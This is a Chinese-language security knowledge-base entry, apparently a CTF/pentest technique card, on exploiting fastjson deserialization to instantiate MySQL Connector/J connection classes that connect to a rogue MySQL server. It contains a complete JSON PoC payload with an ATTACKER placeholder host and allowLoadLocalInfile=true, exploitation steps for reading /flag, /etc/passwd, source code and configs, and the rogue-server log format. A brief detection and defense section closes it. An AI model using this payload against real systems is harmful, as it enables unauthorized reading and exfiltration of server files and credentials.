---
id: web-java-deser-fastjson-mysql-rogue-server-loadlocalinfile-file-read
title: Fastjson 实例化 MySQL 连接类连恶意服务端：allowLoadLocalInfile 触发 LOAD DATA LOCAL 任意文件读取
type: scenario
domain: web
path: web/java/deserialization/fastjson
technique: fastjson-mysql-rogue-server-loadlocalinfile-file-read
tags:
- java
- fastjson
- mysql
- jdbc
- file-read
- load-data-local
- rogue-server
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1138
  verified_at: '2026-12-13T08:53:18+08:00'
  notes: 已对照原文全文与6张图片核对；allowLoadLocalInfile读文件与既有autoDeserialize链机制差异成立；原文未明确驱动版本故未填版本
url: /docs/web/java/deserialization/fastjson/web-java-deser-fastjson-mysql-rogue-server-loadlocalinfile-file-read/
draft: false
kb_aliases:
- 恶意 MySQL 服务端读文件
- allowLoadLocalInfile
- LOAD DATA LOCAL INFILE 读文件
- fileread_ 用户名前缀
- ReplicationMySQLConnection 文件读取
- Java 客户端任意文件读取
---

## 一句话结论

当 fastjson 反序列化点能实例化 MySQL Connector/J 的连接类（如 `com.mysql.cj.jdbc.ha.ReplicationMySQLConnection`）并让驱动按攻击者属性建连时，把 `allowLoadLocalInfile` 设为 `true`、连接指向攻击者的伪 MySQL 服务端，服务端即可要求客户端通过 `LOAD DATA LOCAL INFILE` 上传任意本地文件，把 `/flag` 等文件内容读走——不需要反序列化 gadget，也不依赖目标回显。

## 原理

- fastjson 的 `@type` 可以实例化任意可达类；MySQL 驱动的 `ReplicationMySQLConnection` / `LoadBalancedConnectionProxy` 在构造阶段就会按 `connectionUrl` / `properties` 中的 `host`、`port`、`user` 等建立到 MySQL 的 TCP 连接。
- MySQL 协议的 `LOAD DATA LOCAL INFILE` 是服务端发起、客户端执行的本地文件上传：服务端在协议中指定文件路径，客户端驱动读取该路径把内容发回。默认驱动对该行为有限制，但连接属性 `allowLoadLocalInfile=true` 会放行任意路径。
- 伪 MySQL 服务端（MySQL_Fake_Server 一类工具）把要读取的路径编码进登录用户名（`fileread_/flag` 形式），握手后向客户端发送该路径的 `LOAD DATA LOCAL INFILE` 请求；客户端读到文件后上传，服务端落盘/打印即完成任意文件读取。
- 本条与 autoDeserialize 链的区别：autoDeserialize 是让服务端返回序列化对象触发客户端 `readObject`（RCE），本条只利用驱动的本地文件上传语义（文件读取），更简单、对目标过程无回显要求，但要求该驱动版本接受客户端侧 `allowLoadLocalInfile` 属性。
- 探测：先确认 fastjson 类型解析可用，再用 `java.lang.Class` / 期望类包裹候选类名（如 `com.mysql.cj.protocol.AuthenticationProvider`）观察报错，报错中出现构造器签名说明依赖存在且可实例化。

## 触发条件

- 存在 fastjson 反序列化点，且可用的 autoType / 期望类绕过足以实例化 MySQL 连接类。
- 目标 classpath 有 MySQL Connector/J 8.x（`com.mysql.cj.*` 包；不同小版本连接类字段结构不同）。
- 目标可出网访问攻击者的 MySQL 端口（示例用 3307 规避常见 3306 限制），或可经 SSRF 转发。
- 驱动接受 `allowLoadLocalInfile=true`（8.x 可通过连接属性设置；更高版本默认策略收紧，需按版本确认）。
- 被读取文件对运行进程可读。

## 利用步骤

1. 探测 fastjson 与 MySQL 驱动：提交嵌套 `@type` 探测 JSON，观察报错中是否出现 `com.mysql.cj.jdbc.*` 构造器信息，确认驱动存在。
2. 在公网 VPS 启动伪 MySQL 服务端，开启文件读取模式（如用户名 `fileread_<路径>`）。
3. 构造 fastjson payload：外层用 `java.lang.AutoCloseable` 作期望类，内层 `ReplicationMySQLConnection` + `LoadBalancedConnectionProxy` + `ReplicationConnectionUrl`，properties 指向 VPS 并设置 `allowLoadLocalInfile=true`、`user=fileread_/flag`。
4. 发送请求；伪服务端日志出现登录用户名与 “Start Reading File:/flag”，随后收到文件内容。
5. 换路径继续读取 `/etc/passwd`、应用源码与配置，扩大战果。

## PoC

```json
{
  "@type": "java.lang.AutoCloseable",
  "@type": "com.mysql.cj.jdbc.ha.ReplicationMySQLConnection",
  "proxy": {
    "@type": "com.mysql.cj.jdbc.ha.LoadBalancedConnectionProxy",
    "connectionUrl": {
      "@type": "com.mysql.cj.conf.url.ReplicationConnectionUrl",
      "masters": [{"host": "ATTACKER"}],
      "slaves": [],
      "properties": {
        "host": "ATTACKER",
        "user": "fileread_/flag",
        "port": "3307",
        "dbname": "dbname",
        "password": "pass",
        "allowLoadLocalInfile": "true"
      }
    }
  }
}
```

同一对象里两个 `@type` 是期望类绕过写法（前一个通过检查、后一个负责实例化），不是笔误。

恶意服务端日志特征：

```text
Login Username: fileread_/flag
Start Reading File:/flag
========File Content Preview========
<文件内容>
```

## 变体与关联

- 驱动版本变体：5.1.x 用 `com.mysql.jdbc.JDBC4Connection` + `info` 属性；8.x 早期用本条连接类结构；不同版本字段名与类名需按探测结果调整。
- 读取目标：`/flag`、`/etc/passwd`、应用配置文件、源码；用户名中的路径即服务端请求的文件名。
- 关联：[[web-java-deser-fastjson-mysql-jdbc-autodeserialize]]（同连接类加载路径，改走 autoDeserialize 反序列化 RCE）；[[web-java-deser-fastjson-recon-version-dependency-probe]]（依赖探测）；[[web-java-deser-fastjson-ssrf-callback-body-parse-jdbc-rce]]（SSRF 转发 JDBC）。
- 边界：目标不可出网且无法 SSRF 时不可用；驱动后续版本对 `allowLoadLocalInfile` 有更严格的默认策略，按目标版本验证。

## 检测与防御

- 检测：JSON 中出现 `ReplicationMySQLConnection`、`LoadBalancedConnectionProxy`、`allowLoadLocalInfile`、`fileread_`；应用进程对外发起非预期 3306/3307 连接；MySQL 客户端日志出现 `LOAD DATA LOCAL INFILE`。
- 防御：fastjson 关闭 autoType 并启用 safeMode；升级驱动并保持 `allowLoadLocalInfile=false`；限制应用出网与 SSRF；对 `@type` 做白名单。
- 注意：即使没有 fastjson，其他可控 JDBC URL 的入口（连接池配置注入、JDBC 反序列化触发点）也适用同一恶意服务端手法。
